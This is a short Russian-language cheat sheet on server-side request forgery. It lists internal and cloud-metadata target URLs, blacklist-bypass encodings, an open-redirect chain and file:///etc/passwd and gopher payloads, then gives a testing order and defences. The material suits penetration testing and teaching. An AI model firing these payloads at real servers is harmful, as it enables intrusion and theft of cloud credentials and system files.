# Server-Side Request Forgery (SSRF) — Шпаргалка

## Цель

Заставить **сервер** сделать запрос к внутреннему или иначе недоступному ресурсу.

## Типичные цели

```
http://127.0.0.1
http://localhost
http://[::1]
http://0.0.0.0
http://169.254.169.254          # Cloud metadata (AWS и др.)
http://192.168.0.1
http://10.0.0.1
http://internal-service:8080
```

## Техники обхода

### Обход blacklist
```
http://127.1
http://127.0.0.1.nip.io
http://2130706433               # Decimal IP
http://0x7f000001               # Hex IP
http://127.0.0.1%00.evil.com
http://127.0.0.1#@evil.com
```

### Цепочка через open redirect
```
https://trusted.com/redirect?url=http://169.254.169.254/
```

### Другие протоколы
```
file:///etc/passwd
dict://
gopher://
```

## Порядок тестирования

1. Найти параметр URL, который сервер сам запрашивает (`url=`, `path=`, `dest=`, webhook, генератор PDF…)
2. Указать collaborator / Burp Collaborator / request bin
3. Пробовать localhost и внутренние IP
4. Если облако — metadata endpoint'ы
5. Тестировать обходы фильтров

## Защита

- Allowlist разрешённых доменов / IP
- Блокировать link-local, loopback, private ranges
- По возможности не принимать «сырые» URL от пользователя
- Сегментация сети (приложение не должно достучаться до чувствительных внутренних сервисов)
